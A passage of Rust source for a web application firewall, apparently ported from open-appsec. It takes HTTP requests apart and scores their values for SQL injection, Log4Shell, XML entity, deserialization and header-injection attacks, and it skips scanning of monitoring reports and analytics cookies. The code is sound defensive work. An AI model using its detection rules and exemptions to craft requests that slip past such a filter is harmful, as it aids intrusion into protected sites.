//! Inspects one HTTP request: takes it apart the way open-appsec does and judges
//! every value in it. Port of the request side of Waf2Engine.cc
//! (`Waf2Transaction`) and of `Scanner::onKv` in WaapScanner.cc.
//!
//! With `Learning`, what a site's own traffic has shown is used as well:
//! keywords that are ordinary in a parameter stop counting there, the score of
//! the worst value is adjusted by how its sender has behaved so far, and the
//! keyword scores themselves are adjusted from what was taken for false and true
//! positives. Without it, the score is the model's raw score.
//!
//! Where this goes further than the original, each on purpose:
//! - a form body with a single field is scanned whole, as the original does,
//!   but exceptions and the report know the field's name;
//! - `Authorization: Basic` credentials are decoded and scanned;
//! - an XML body in an encoding that hides ASCII (UTF-7, UTF-32, EBCDIC) is
//!   reported as an evasion instead of being left unread.

use crate::extra;
use crate::plain;
use crate::deep_parser::{ContentType, DeepParser, LearnedTypes, RequestInfo, ValueContext, ValueReceiver};
use crate::indicators::{Config as LearningConfig, Indicators, KeyContext, Sender, Transaction};
use crate::reputation::{self, Reputation};
use crate::score_learning::{ScoreData, ScoreLearning};
use crate::scores::{self, Scores};
use std::sync::Arc;
use std::time::Instant;
use crate::trees;
use crate::model::{Finding, Model, ThreatLevel, SCORE_THRESHOLD};
use crate::parser::Parser;
use crate::parsers::content_type::ContentTypeParser;
use crate::parsers::delimiter::ParserDelimiter;
use crate::parsers::raw::ParserRaw;
use crate::parsers::url_encode::ParserUrlEncode;
use crate::scan::ScanResult;
use crate::unescape::unescape;
use crate::util::test_url_bad_utf8_evasion;
use crate::value_stats::check_url_encoded;
use serde::Deserialize;
use std::collections::BTreeSet;

/// A form body is held up to this size before it is read, to tell whether it
/// is a single field (which is scanned whole, as in the original).
const FORM_HOLD: usize = 64 * 1024;

/// With a deadline, a body is read in pieces of this size, the deadline
/// checked between them: the most that runs over it.
const TIMED_PIECE: usize = 16 * 1024;

/// The original ignores what a CSP report field scores below this.
const CSP_REPORT_FLOOR: f64 = 8.0;

/// What a random token is reported at: only a high threat, as the weak
/// findings in one are the chance sequences of its random characters.
const TOKEN_FLOOR: f64 = 6.0;

/// How a SQL construct ordinary text does not hold is scored: high, but below
/// what a scan that finds a whole statement gives.
const SQL_CONSTRUCT_SCORE: f64 = 7.0;
/// How a value a signature could not be run to the end on is scored.
const UNFINISHED_SCAN_SCORE: f64 = 8.0;

/// What the XML parser hands over where a document declares an external entity.
const XML_ENTITY_MARKER: &[u8] = b"08a80340-06d3-11ea-9f87-0242ac11000f";

/// One place where findings are to be ignored, fully or in part. Every condition
/// that is set has to hold.
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, schemars::JsonSchema)]
#[serde(default, deny_unknown_fields)]
pub struct Exception {
    /// The request path is this, or under it, as the origin reads the path
    /// (`/api` covers `/api` and `/api/x`, not `/api-admin`).
    pub path: Option<String>,
    /// Part of the request: `url`, `url_param`, `header`, `cookie`, `body`, `referer`, `referer_param`.
    pub location: Option<String>,
    /// Name of the parameter, header or cookie, as shown in the log.
    pub param: Option<String>,
    /// Only these indicators are ignored there. Empty: the value is not judged at all.
    pub indicators: Vec<String>,
}

/// How detection is adjusted for a deployment.
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, schemars::JsonSchema)]
#[serde(default, deny_unknown_fields)]
pub struct Tuning {
    /// Kinds of attack that are not reported, by the model's names ("SQL Injection", ...).
    pub disabled_attack_types: BTreeSet<String>,
    /// Single keywords or pattern names that never count.
    pub disabled_indicators: BTreeSet<String>,
    pub exceptions: Vec<Exception>,
    /// Monitoring products in use on the sites behind this deployment, whose
    /// browser scripts' reports are let be: `dynatrace`, `tealeaf`. Each is
    /// known by the address it reports to, so name only those in use: a
    /// request to such an address is then read as a report, not as input to
    /// the application.
    pub monitoring: BTreeSet<String>,
}

impl Tuning {
    /// Catches names that match nothing in the model: a typo would otherwise
    /// leave a setting silently without effect.
    pub fn check(&self, model: &Model) -> Result<(), String> {
        let known: BTreeSet<&str> = model.signatures.attack_types.values().flatten().map(String::as_str).collect();
        for name in &self.disabled_attack_types {
            if !known.contains(name.as_str()) {
                let list: Vec<&str> = known.iter().copied().collect();
                return Err(format!("unknown attack type '{name}' (the model has: {})", list.join(", ")));
            }
        }
        for name in &self.monitoring {
            if !Reporter::ALL.iter().any(|reporter| reporter.name() == name) {
                let known: Vec<&str> = Reporter::ALL.iter().map(|reporter| reporter.name()).collect();
                return Err(format!("monitoring: unknown product '{name}' (known: {})", known.join(", ")));
            }
        }
        const LOCATIONS: [&str; 7] = ["url", "url_param", "header", "cookie", "body", "referer", "referer_param"];
        for exception in &self.exceptions {
            if exception.location.as_deref().is_some_and(|l| !LOCATIONS.contains(&l)) {
                return Err(format!("exception: unknown location '{}' (use {})", exception.location.as_deref().unwrap_or(""), LOCATIONS.join(", ")));
            }
            if exception.path.is_none() && exception.location.is_none() && exception.param.is_none() {
                return Err("exception: needs at least one of path, location, param".into());
            }
        }
        Ok(())
    }
}

/// How many request parts the clean cache remembers. Each costs a few dozen
/// bytes, so this is a few megabytes.
pub const CLEAN_CACHE_ENTRIES: usize = 256 * 1024;

/// Request parts (an address, one header, a body) whose scan found nothing at
/// all. Such a part is skipped the next time it comes: most of a request repeats
/// from one request to the next (cookies, User-Agent, Accept headers, the
/// address of a popular page).
///
/// Only a part in which the scan found no keyword whatsoever is remembered, so
/// what is skipped does not depend on tuning, exceptions or scores, which only
/// ever take findings away. Parts are remembered by a 128-bit keyed hash; the
/// key is random per process, so nobody can craft a part that passes for
/// another.
pub struct CleanCache {
    seen: quick_cache::sync::Cache<u128, ()>,
    keys: (ahash::RandomState, ahash::RandomState),
}

impl CleanCache {
    pub fn new(entries: usize) -> Self {
        Self { seen: quick_cache::sync::Cache::new(entries.max(1)), keys: (Default::default(), Default::default()) }
    }

    fn key(&self, context: &[u8], parts: &[&[u8]]) -> u128 {
        use std::hash::{BuildHasher, Hasher};
        let hash = |state: &ahash::RandomState| {
            let mut hasher = state.build_hasher();
            hasher.write(context);
            for part in parts {
                // with lengths, so that two different splits cannot hash alike
                hasher.write_usize(part.len());
                hasher.write(part);
            }
            hasher.finish()
        };
        (u128::from(hash(&self.keys.0)) << 64) | u128::from(hash(&self.keys.1))
    }

    fn is_clean(&self, key: u128) -> bool {
        self.seen.get(&key).is_some()
    }

    fn mark_clean(&self, key: u128) {
        self.seen.insert(key, ());
    }
}

/// What one site has learned from its own traffic. Shared by all requests to
/// that site.
pub struct Learning {
    pub indicators: Indicators,
    pub reputation: Reputation,
    pub scores: ScoreLearning,
    /// Learning windows closed so far. With learning, a clean part is only
    /// skipped for the sender that sent it within the same window: learning
    /// counts which senders send what per window, and skipping a repeat from the
    /// same sender in the same window tells it nothing new.
    windows: std::sync::atomic::AtomicU64,
}

impl Learning {
    pub fn new(model: &Model, config: LearningConfig) -> Result<Self, String> {
        Ok(Self {
            indicators: Indicators::new(config)?,
            reputation: Reputation::new(),
            scores: ScoreLearning::for_asset(model.score_pools.clone()),
            windows: Default::default(),
        })
    }

    /// To be called regularly with the time since start: closes learning windows
    /// when they are due. True if one was closed, which is a good moment to save.
    pub fn tick(&self, now: std::time::Duration) -> bool {
        let closed = self.indicators.tick(now);
        if closed {
            self.windows.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        }
        closed
    }

    pub fn save(&self) -> serde_json::Value {
        serde_json::json!({ "indicators": self.indicators.save(), "reputation": self.reputation.snapshot(), "scores": self.scores.save() })
    }

    pub fn load(&self, saved: &serde_json::Value) -> Result<(), String> {
        self.indicators.load(&saved["indicators"])?;
        let reputation = serde_json::from_value(saved["reputation"].clone()).map_err(|e| format!("saved reputation: {e}"))?;
        self.reputation.restore(reputation);
        if !saved["scores"].is_null() {
            self.scores.load(&saved["scores"])?;
        }
        Ok(())
    }
}

/// Where a request comes from, as far as learning is concerned.
#[derive(Debug, Clone, Copy, Default)]
pub struct Origin<'a> {
    /// Name of the site, to keep what is learned for different sites apart.
    pub site: &'a str,
    /// The client's address.
    pub source: &'a str,
    /// Who the sender is for learning: the client's address, or a user named by
    /// the request (see `source_id`). Empty means the client's address.
    pub sender: &'a str,
    /// The nearest address the request came from that is not a trusted proxy
    /// (see `SourceIdentifiers::proxy_address`).
    pub proxy_ip: Option<&'a str>,
    /// The `sm_user` header, empty if absent.
    pub sm_user: &'a str,
    pub user_agent: &'a str,
    /// The request's path and query.
    pub uri: &'a str,
    pub host: &'a str,
    pub referer: &'a str,
    pub x_forwarded_for: &'a str,
    pub cookie: &'a str,
    /// When inspection of this request has to stop: a body made to be costly
    /// to take apart must not hold a worker. See `Inspected::complete`.
    pub deadline: Option<Instant>,
}

/// What `inspect_part` found, and whether it got through the whole part.
pub struct Inspected {
    pub hit: Option<Hit>,
    /// False when the deadline came first: the rest of the part was not read.
    pub complete: bool,
}

/// The part of a request to inspect.
pub enum Part<'p, H> {
    /// The request line and headers.
    Head { headers: H },
    /// The body, or the beginning of it. `content_type` is the header's value.
    Body { content_type: Option<&'p [u8]>, data: &'p [u8] },
}

/// Inspects a part of a request and judges the worst value in it, using what
/// the site has learned if `learning` is given. Reads the whole part whatever
/// `origin.deadline` says; see `inspect_part`.
pub fn inspect<'h>(
    model: &Model,
    tuning: &Tuning,
    learning: Option<&Learning>,
    origin: &Origin,
    part: Part<'_, impl Iterator<Item = (&'h [u8], &'h [u8])> + Clone>,
) -> Option<Hit> {
    let origin = Origin { deadline: None, ..*origin };
    inspect_part(model, tuning, learning, &origin, part).hit
}

/// Like `inspect`, but stops reading a body once `origin.deadline` has passed.
pub fn inspect_part<'h>(
    model: &Model,
    tuning: &Tuning,
    learning: Option<&Learning>,
    origin: &Origin,
    part: Part<'_, impl Iterator<Item = (&'h [u8], &'h [u8])> + Clone>,
) -> Inspected {
    let path = origin.uri.split(['?', ';']).next().unwrap_or("");
    let sender_id = if origin.sender.is_empty() { origin.source } else { origin.sender };
    let sender = Sender {
        source_id: sender_id,
        remote_addr: origin.source,
        proxy_ip: origin.proxy_ip,
        x_forwarded_for: origin.x_forwarded_for,
        sm_user: origin.sm_user,
        cookie: origin.cookie,
    };
    let context = KeyContext { uri: origin.uri, host: origin.host, referer: origin.referer };
    let learned = learning.map(|l| l.indicators.transaction(model, context, &sender));

    // What a clean part is remembered under, besides the part itself
    let mut context = Vec::new();
    if let Some(learning) = learning {
        context.extend_from_slice(&learning.windows.load(std::sync::atomic::Ordering::Relaxed).to_le_bytes());
        for text in [origin.site, sender_id] {
            context.extend_from_slice(&text.len().to_le_bytes());
            context.extend_from_slice(text.as_bytes());
        }
    }

    let mut inspector = Inspector::new(model, tuning, path);
    inspector.set_deadline(origin.deadline);
    inspector.cache_context = Some(context);
    inspector.sink.learned = learned.as_ref();
    inspector.sink.scores = learning.map(|l| l.scores.snapshot());
    inspector.deep.set_learned_types(learned.as_ref().map(|learned| learned as &(dyn LearnedTypes + Sync)));
    match part {
        Part::Head { headers } => inspector.head(origin.uri.as_bytes(), headers),
        Part::Body { content_type, data } => {
            if let Some(content_type) = content_type {
                inspector.content_type(content_type);
            }
            inspector.cached(&[b"body", content_type.unwrap_or_default(), data], |inspector| {
                inspector.body(data);
                inspector.end_body();
            });
        }
    }
    let excepted = inspector.skip;
    let complete = !inspector.out_of_time();
    let mut hit = inspector.into_worst();
    // Learning counts senders, and an attacker can be several: what it sends
    // would be learned as ordinary and then pass for everyone
    if let Some(learned) = &learned {
        if hit.as_ref().is_some_and(|hit| ThreatLevel::of(hit.finding.score) >= ThreatLevel::High) {
            learned.discard();
        }
    }

    // The sender's record: clean requests build it up, attacks run it down, and
    // it weighs on how a finding is finally judged.
    if let (Some(learning), false) = (learning, excepted) {
        let no_keywords = Vec::new();
        let outcome = learning.reputation.analyze(&reputation::Input {
            site_id: origin.site,
            source_identifier: sender_id,
            user_agent: origin.user_agent,
            uri: &reputation::normalize_uri(origin.uri),
            param: hit.as_ref().map_or("", |h| h.param.as_str()),
            keyword_matches: hit.as_ref().map_or(&no_keywords, |h| &h.finding.scan.keyword_matches),
            score: hit.as_ref().map_or(0.0, |h| h.finding.score),
            location: hit.as_ref().map_or("", |h| h.location.as_str()),
        });
        if let Some(hit) = &mut hit {
            // Not in the original: a sender is held to its record only once it
            // has one. The original's score treats a sender it has not seen
            // much of nearly as one with attacks behind it, raising a weak
            // finding up to 1.7 times, which turns ordinary visitors' noise
            // into refusals. The record may still lower a score.
            hit.final_score = if outcome.attacked_before { outcome.final_score } else { outcome.final_score.min(hit.finding.score) };
            hit.threat = ThreatLevel::of(hit.final_score);
        }
        // and what this request was taken for adjusts the keyword scores
        let no_strings: Vec<String> = Vec::new();
        let pool = hit.as_ref().map_or(scores::KEYWORDS_SCORE_POOL_BASE, |h| scores::get_score_pool_name_by_location(&h.location));
        learning.scores.learn_score(
            &ScoreData {
                source_identifier: sender_id,
                user_agent: origin.user_agent,
                sample: hit.as_ref().map_or(&b""[..], |h| &h.finding.scan.unescaped_line),
                relative_reputation: outcome.relative_reputation,
                fp_classification: outcome.fp_classification,
                keywords_matches: hit.as_ref().map_or(&no_strings, |h| &h.finding.scan.keyword_matches),
                keywords_combinations: hit.as_ref().map_or(&no_strings, |h| &h.finding.combinations),
            },
            pool,
            false,
        );
    }
    Inspected { hit, complete }
}

/// A value of the request that looks like an attack.
#[derive(Debug, Clone, PartialEq)]
pub struct Hit {
    /// Part of the request it was found in.
    pub location: String,
    /// Its name there; nested names are joined with dots.
    pub param: String,
    pub threat: ThreatLevel,
    /// The score the threat level is taken from: the finding's own score, or with
    /// learning that score weighed by the sender's record.
    pub final_score: f64,
    pub finding: Finding,
}

/// A value the scan found something in, and what it was scored from. Detection
/// keeps only the worst of them; a trainer fitting the model's scores needs all.
#[derive(Debug, Clone)]
pub struct Scored {
    pub location: String,
    /// Its name there, as exceptions and the report give it.
    pub param: String,
    /// The keywords the score was looked up by, sorted.
    pub keywords: Vec<String>,
    /// Names of the pattern groups that matched.
    pub patterns: Vec<String>,
    /// The value as the scan read it: decoded and lowercased.
    pub line: Vec<u8>,
    pub score: f64,
    /// The least score this value is reported at.
    pub floor: f64,
}

/// Judges the values the deep parser hands over, and keeps the worst.
struct Sink<'a> {
    model: &'a Model,
    tuning: &'a Tuning,
    /// Exceptions whose path fits this request.
    exceptions: Vec<&'a Exception>,
    /// What the site has learned, seen from this request.
    learned: Option<&'a Transaction<'a>>,
    /// The site's learned keyword scores; the model's own when not learning.
    scores: Option<Arc<Scores>>,
    best: Option<Hit>,
    /// Keep any finding, however low: used to double-check a URL piece by piece.
    ignore_score: bool,
    /// The name of the one field of a form body, which the scan itself does not
    /// see since such a body is scanned whole.
    form_field: Option<String>,
    /// How many times a scan found anything, however little.
    found: usize,
    /// The least score the value being judged is reported at: raised for
    /// values whose shape explains weak findings (see `quiet_below`).
    floor: f64,
    /// Every scored value, when asked for (see `Inspector::collect_scored`).
    scored: Option<Vec<Scored>>,
    /// The monitoring product the request's path is an address of, if any.
    reporter: Option<Reporter>,
    /// When scanning has to stop: no value is scanned after it.
    deadline: Option<Instant>,
    out_of_time: bool,
}

/// Products whose browser scripts report to the site they run on, in formats
/// that are punctuation from end to end. Their reports are let be where both
/// the address and the report's form are theirs.
#[derive(Clone, Copy, PartialEq)]
enum Reporter {
    /// The browser agent's beacons, sent to `/rb_<id>` under any folder.
    Dynatrace,
    /// Tealeaf's session replay: whole pages, posted to `TealeafTarget.jsp`.
    Tealeaf,
}

impl Reporter {
    const ALL: [Reporter; 2] = [Reporter::Dynatrace, Reporter::Tealeaf];

    fn name(self) -> &'static str {
        match self {
            Reporter::Dynatrace => "dynatrace",
            Reporter::Tealeaf => "tealeaf",
        }
    }

    /// The product `path` is an address of.
    fn at(path: &str) -> Option<Self> {
        let last = path.rsplit('/').next().unwrap_or("");
        let id = last.strip_prefix("rb_").filter(|id| id.len() >= 6 && id.bytes().all(|c| c.is_ascii_alphanumeric()));
        if id.is_some() {
            Some(Reporter::Dynatrace)
        } else if last.eq_ignore_ascii_case("TealeafTarget.jsp") {
            Some(Reporter::Tealeaf)
        } else {
            None
        }
    }

    /// Whether `value`, found at `location` under `param`, is a report of this
    /// product's.
    fn sent(self, value: &[u8], location: &str, param: &str) -> bool {
        match self {
            Reporter::Dynatrace => location == "body" && matches!(param, "" | "$a") && plain::dynatrace_beacon(value),
            // the page is taken apart before it gets here: its pieces are
            // known by the name of the field they came in
            Reporter::Tealeaf => location == "body" && param.contains("domCapture"),
        }
    }
}

impl Sink<'_> {
    fn judge(&mut self, value: &[u8], location: &str, param: &str, is_binary: bool, split: Option<&str>) {
        // the name exceptions and the report use; scoring keeps the scan's own
        let named = match (&self.form_field, location, param) {
            (Some(field), "body", "") => field.clone(),
            _ => param.to_string(),
        };
        let named = named.as_str();
        if !is_binary {
            self.extra(value, location, param, named, split);
        } else if extra::serialized_stream(value) {
            self.report_certain(location, named, "serialized_object", "Insecure Deserialization", 9.0);
        }
        // What is harmless by its form is not there for the signatures. A value
        // still encoded is looked at as the scan will read it.
        let decoded = (!is_binary && value.iter().any(|c| matches!(c, b'%' | b'&'))).then(|| unescape(value));
        let reduced = match (is_binary, &decoded) {
            (true, _) => None,
            (false, Some(decoded)) => plain::reduce(decoded).or_else(|| plain::reduce(value)),
            (false, None) => plain::reduce(value),
        };
        if !is_binary && (plain::element_path(value) || decoded.as_deref().is_some_and(plain::element_path)) {
            return;
        }
        let value = reduced.as_deref().unwrap_or(value);
        let Some(mut scan) = self.model.signatures.apply(value, location, is_binary, split) else {
            return;
        };
        if scan.unfinished {
            // made too costly to scan, which nothing but an evasion is
            self.report_certain(location, named, "unfinished_scan", "Evasion Techniques", UNFINISHED_SCAN_SCORE);
        }
        self.found += 1;
        let mut ignored: BTreeSet<&str> = self.tuning.disabled_indicators.iter().map(String::as_str).collect();
        for exception in &self.exceptions {
            let here = exception.location.as_deref().is_none_or(|l| l == location) && exception.param.as_deref().is_none_or(|p| p == named);
            if here && exception.indicators.is_empty() {
                return;
            }
            if here {
                ignored.extend(exception.indicators.iter().map(String::as_str));
            }
        }
        if !ignored.is_empty() {
            scan.keyword_matches.retain(|kw| !ignored.contains(kw.as_str()));
            scan.regex_matches.retain(|name| !ignored.contains(name.as_str()));
            scan.found_patterns.retain(|group, _| !ignored.contains(group.as_str()));
            if scan.keyword_matches.is_empty() && scan.found_patterns.is_empty() {
                return;
            }
        }
        // A kind of attack left alone takes its evidence with it, before the
        // score: otherwise the same score stands, under the names of whatever
        // weaker kinds the value also touches.
        if !self.tuning.disabled_attack_types.is_empty() {
            let disabled = &self.tuning.disabled_attack_types;
            let left_alone = |group: &str| self.model.signatures.attack_types.get(group).is_some_and(|types| !types.is_empty() && types.iter().all(|t| disabled.contains(t)));
            let groups: Vec<String> = scan.found_patterns.keys().filter(|g| left_alone(g)).cloned().collect();
            if !groups.is_empty() {
                // what the kind matched goes from every group, a general one too
                let mut gone: BTreeSet<String> = BTreeSet::new();
                for group in groups {
                    gone.extend(scan.found_patterns.remove(&group).unwrap_or_default());
                    gone.insert(group);
                }
                for texts in scan.found_patterns.values_mut() {
                    texts.retain(|text| !gone.contains(text));
                }
                scan.found_patterns.retain(|_, texts| !texts.is_empty());
                scan.keyword_matches.retain(|kw| !gone.contains(kw));
                scan.regex_matches.retain(|name| !gone.contains(name));
                if scan.found_patterns.is_empty() {
                    return;
                }
                // and from the value the trees read, which they take apart themselves
                for text in gone.iter().filter(|text| !text.is_empty()) {
                    blank(&mut scan.unescaped_line, text.as_bytes());
                }
            }
        }

        let learned = self.learned;
        let sample = scan.unescaped_line.clone();
        let scores = self.scores.as_deref().unwrap_or(&self.model.scores);
        let mut finding = self.model.score_using(scores, scan, location, param, |keywords| {
            if let Some(learned) = learned {
                learned.apply_learning(location, param, &sample, keywords);
            }
        });
        finding.attack_types.retain(|kind| !self.tuning.disabled_attack_types.contains(kind));
        if finding.attack_types.is_empty() {
            return;
        }
        // a probe for a known path asks for that path, not for a static file
        // in a folder of the same name
        let probe_only = finding.attack_types.iter().all(|kind| kind == "Vulnerability Scanning");
        let path_like = location == "url" || location == "referer";
        if probe_only && path_like && (extra::static_asset_path(value) || extra::bare_system_folder(value)) {
            return;
        }
        let floor = if self.ignore_score { 0.0 } else { SCORE_THRESHOLD.max(self.floor) };
        if let Some(scored) = &mut self.scored {
            scored.push(Scored {
                location: location.to_string(),
                param: named.to_string(),
                keywords: finding.keywords.clone(),
                patterns: finding.patterns.clone(),
                line: finding.scan.unescaped_line.clone(),
                score: finding.score,
                floor,
            });
        }
        // the trees take the table's score and the floor as two of what they
        // read, and their score stands for both
        let floor = match &self.model.trees {
            Some(trees) => {
                let value = trees::Value { line: &finding.scan.unescaped_line, keywords: &finding.keywords, patterns: &finding.patterns, score: finding.score, floor };
                finding.score = trees.score(trees.probability(&value));
                SCORE_THRESHOLD
            }
            None => SCORE_THRESHOLD.max(self.floor),
        };
        let reportable = self.ignore_score || finding.score >= floor;
        if reportable && self.best.as_ref().is_none_or(|best| finding.score > best.finding.score) {
            self.best = Some(Hit {
                location: location.to_string(),
                param: named.to_string(),
                threat: ThreatLevel::of(finding.score),
                final_score: finding.score,
                finding,
            });
        }
    }
}

impl Sink<'_> {
    /// Our own detections, for what the model scores too low (see `extra`).
    fn extra(&mut self, value: &[u8], location: &str, param: &str, named: &str, split: Option<&str>) {
        // decoded only when there is something to decode
        let decoded = value.iter().any(|c| matches!(c, b'%' | b'&' | b'\\' | b'+')).then(|| unescape(value));
        self.anywhere(value, decoded.as_deref(), location, named);
        if let Some(construct) = extra::sql_construct(value).or_else(|| decoded.as_deref().and_then(extra::sql_construct)) {
            self.report_certain(location, named, construct, "SQL Injection", SQL_CONSTRUCT_SCORE);
        } else if extra::hex_statement(value) || decoded.as_deref().is_some_and(extra::hex_statement) {
            self.report_certain(location, named, "sql_hex_statement", "SQL Injection", SQL_CONSTRUCT_SCORE);
        }
        self.constructs(value, decoded.as_deref(), location, named);
        // what MySQL would run, scanned like the value itself
        if let Some(unwrapped) = extra::unwrap_mysql_comments(decoded.as_deref().unwrap_or(value)) {
            self.judge(&unwrapped, location, param, false, split);
        }
    }

    /// What the model has no signature for (see `extra::construct`).
    fn constructs(&mut self, value: &[u8], decoded: Option<&[u8]>, location: &str, named: &str) {
        // a visitor's Referer and Origin name where they come from, and people do come from anywhere
        let names_a_place = location.starts_with("referer") || location == "header" && named.eq_ignore_ascii_case("origin");
        if !names_a_place {
            let text = decoded.unwrap_or(value);
            let in_path = || (location == "url").then(|| extra::addresses_in_path(text).find_map(extra::construct)).flatten();
            let decoded = decoded.filter(|decoded| *decoded != value);
            let found = extra::construct_or_command(value).or_else(|| decoded.and_then(extra::construct_or_command)).or_else(in_path);
            if let Some((name, kind, score)) = found.filter(|(name, _, _)| location != "url" || !extra::ONLY_IN_PARAMETERS.contains(name)) {
                self.report_certain(location, named, name, kind, score);
            }
        }
        if matches!(location, "url" | "url_param" | "cookie" | "header") && (extra::header_injection(value) || decoded.is_some_and(extra::header_injection)) {
            self.report_certain(location, named, "header_injection", "HTTP Response Splitting", 8.0);
        }
    }

    /// What is an attack wherever it is written, a monitoring product's report
    /// included: whatever logs the text is its target.
    fn anywhere(&mut self, value: &[u8], decoded: Option<&[u8]>, location: &str, named: &str) {
        if extra::log4shell(value) || decoded.is_some_and(extra::log4shell) {
            self.report_certain(location, named, "log4shell", "Remote Code Execution", 10.0);
        }
    }

    /// Whether the value is a report of the monitoring product this request
    /// is addressed to. Such a report is not scanned.
    fn reported(&mut self, value: &[u8], location: &str, param: &str) -> bool {
        if !self.reporter.is_some_and(|reporter| reporter.sent(value, location, param)) {
            return false;
        }
        let decoded = value.contains(&b'%').then(|| unescape(value));
        self.anywhere(value, decoded.as_deref(), location, param);
        true
    }

    /// Something that needs no scoring to be called an attack.
    fn report_certain(&mut self, location: &str, param: &str, keyword: &str, attack_type: &str, score: f64) {
        self.found += 1;
        let excepted = self.exceptions.iter().any(|e| {
            e.indicators.is_empty() && e.location.as_deref().is_none_or(|l| l == location) && e.param.as_deref().is_none_or(|p| p == param)
        });
        if excepted || self.tuning.disabled_attack_types.contains(attack_type) || self.tuning.disabled_indicators.contains(keyword) {
            return;
        }
        if self.best.as_ref().is_some_and(|best| best.finding.score >= score) {
            return;
        }
        let finding = Finding {
            score,
            keywords: vec![keyword.to_string()],
            combinations: Vec::new(),
            patterns: Vec::new(),
            attack_types: BTreeSet::from([attack_type.to_string()]),
            scan: ScanResult { keyword_matches: vec![keyword.to_string()], ..Default::default() },
        };
        self.best = Some(Hit { location: location.to_string(), param: param.to_string(), threat: ThreatLevel::of(score), final_score: score, finding });
    }
}

/// Every occurrence of `text` in `line` turned to spaces.
fn blank(line: &mut [u8], text: &[u8]) {
    let mut at = 0;
    while let Some(found) = line[at..].windows(text.len()).position(|w| w == text) {
        let start = at + found;
        line[start..start + text.len()].fill(b' ');
        at = start + text.len();
    }
}

impl Sink<'_> {
    /// Checked before each value, so that a part made of many values cannot
    /// run on: a header of a thousand list items is a thousand scans.
    fn past_deadline(&mut self) -> bool {
        self.out_of_time |= self.deadline.is_some_and(|deadline| Instant::now() >= deadline);
        self.out_of_time
    }
}

impl ValueReceiver for Sink<'_> {
    fn on_markup(&mut self, markup: &[u8], context: &ValueContext) {
        if self.past_deadline() {
            return;
        }
        let location = String::from_utf8_lossy(context.location);
        let param = String::from_utf8_lossy(context.param_name);
        if extra::xml_declarations(markup) {
            self.report_certain(&location, &param, "xml_entity", "XML External Entity", 10.0);
        }
        if self.reported(markup, &location, &param) {
            return;
        }
        if extra::markup_with_script(markup) {
            self.judge(markup, &location, &param, false, None);
        }
    }

    fn on_list(&mut self, list: &[u8], context: &ValueContext) {
        if self.past_deadline() {
            return;
        }
        let location = String::from_utf8_lossy(context.location);
        let param = String::from_utf8_lossy(context.param_name);
        let decoded = list.iter().any(|c| matches!(c, b'%' | b'&' | b'\\' | b'+')).then(|| unescape(list));
        self.constructs(list, decoded.as_deref(), &location, &param);
    }

    fn on_value(&mut self, key: &[u8], value: &[u8], _flags: u32, _parser_depth: usize, context: &ValueContext) -> i32 {
        if self.past_deadline() {
            return 0;
        }
        let location = String::from_utf8_lossy(context.location);
        let param = String::from_utf8_lossy(context.param_name);
        let is = |part: &str| location == part;

        // Cookies set by analytics scripts: random-looking, and on every site
        let analytics = ["_ga", "_gid", "_gat", "fnserr", "__fn1522082288", "_fn_nsess"].contains(&param.as_ref())
            || ["_ga_", "_gac_", "_gat_"].iter().any(|prefix| param.starts_with(prefix));
        if is("cookie") && analytics {
            return 0;
        }
        if is("cookie") && extra::client_side_cookie(&param) {
            return 0;
        }
        // every value seen is an observation of what is normal in its place
        if let Some(learned) = self.learned {
            learned.log_param_hit(&location, &param, &unescape(value));
        }
        let mut value = value;
        if context.depth == 0 && is("cookie") && value.len() >= 2 {
            let quoted = |q: u8| value[0] == q && value[value.len() - 1] == q;
            if quoted(b'"') || quoted(b'\'') {
                value = &value[1..value.len() - 1];
            }
        }

        // The XML parser reports this in place of an external entity declaration:
        // a document that pulls in files or addresses is an attack in itself
        if value == XML_ENTITY_MARKER {
            self.report_certain(&location, &param, "xml_entity", "XML External Entity", 10.0);
            return 0;
        }
        if value == extra::SERIALIZED_OBJECT_MARKER {
            self.report_certain(&location, &param, "serialized_php_object", "Insecure Deserialization", 8.0);
            return 0;
        }
        // before the value is taken apart: a report is known by its beginning
        if self.reported(value, &location, &param) {
            return 0;
        }
        // a name that is an attack whatever its value
        let key_too = || (key != param.as_bytes()).then(|| String::from_utf8_lossy(key)).and_then(|key| extra::name_construct(&key));
        if let Some((name, kind, score)) = extra::name_construct(&param).or_else(key_too) {
            self.report_certain(&location, &param, name, kind, score);
        }
        // A form of one field arrives whole, as `name=value`: what is looked
        // for in a name, or at the start of a value, is looked for in its halves
        if is("body") && param.is_empty() {
            let name_end = value.iter().take(256).position(|c| !(c.is_ascii_alphanumeric() || b"_.-$[]'\"%".contains(c)));
            if let Some(equals) = name_end.filter(|at| value[*at] == b'=' && *at > 0) {
                let name = String::from_utf8_lossy(&unescape(&value[..equals])).into_owned();
                // decoded and no more: `unescape` also lowers the case, which says what a stream is
                let field = decode_percent(&value[equals + 1..]);
                if let Some((keyword, kind, score)) = extra::name_construct(&name).or_else(|| extra::construct(&field)) {
                    self.report_certain(&location, &name, keyword, kind, score);
                }
            }
        }

        // The name itself can carry the attack
        let bad_encoding = context.key_depth == 2
            && is("url_param")
            && key != unescape(key)
            && (!check_url_encoded(key) || !check_url_encoded(value));
        let split_url = context.key_depth == 2 && is("url") && !param.is_empty() && key != b"url.id";
        // in JSON or a form inside a value too: the last name is the one written there
        let name = if context.depth == 0 { key } else { key.rsplit(|c| *c == b'.').next().unwrap_or(key) };
        let odd_name = (context.depth == 0 || is("body") || is("url_param"))
            && (is("cookie") || is("referer_param") || is("url_param") || is("body"))
            && !self.model.signatures.good_header_name.has_sure_match(name);
        if bad_encoding || split_url || odd_name {
            self.judge(key, &location, &param, false, None);
        }

        // what a browser sends for a link's `ping` attribute
        if is("body") && context.depth == 0 && value.trim_ascii_end().strip_suffix(b"\0").unwrap_or(value).eq_ignore_ascii_case(b"PING") {
            return 0;
        }
        if let Some(parts) = extra::parts(value).filter(|_| !context.is_binary_data) {
            for part in parts {
                self.judge(&part, &location, &param, false, None);
            }
            return 0;
        }
        self.floor = quiet_below(value, &location, &param, context);
        self.judge(value, &location, &param, context.is_binary_data, context.split_type);
        self.floor = 0.0;
        0
    }
}

/// The least score a value is reported at, when its shape explains weak
/// findings: a scan finds bits of everything in a report of a page's
/// security policy, or in a random token.
fn quiet_below(value: &[u8], location: &str, param: &str, context: &ValueContext) -> f64 {
    // As the original: a CSP violation report quotes the page's policy and
    // what it blocked
    if location == "body" && context.actual_parser == "jsonParser" {
        // a policy that is nothing but a policy is not reported at all
